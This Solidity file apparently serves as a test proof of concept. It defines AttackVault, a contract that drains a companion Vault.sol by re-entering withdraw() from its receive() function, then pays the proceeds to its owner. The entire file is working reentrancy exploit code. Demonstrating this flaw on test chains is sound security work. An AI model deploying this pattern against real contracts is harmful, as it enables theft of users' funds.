// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

/// @title AttackVault — reentrancy attacker for Vault.sol
/// @notice Deposits 1 ETH, then re-enters withdraw() from receive()
/// until the vault is empty. Local test chain only.
contract AttackVault {
    IVault public vault;
    address public owner;
    uint256 public reentries;

    constructor(address _vault) {
        vault = IVault(_vault);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.value > 0, "need seed ETH");
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance > 0 && reentries < 20) {
            reentries++;
            vault.withdraw();
        }
    }

    function collect() external {
        require(msg.sender == owner, "not owner");
        payable(owner).transfer(address(this).balance);
    }
}
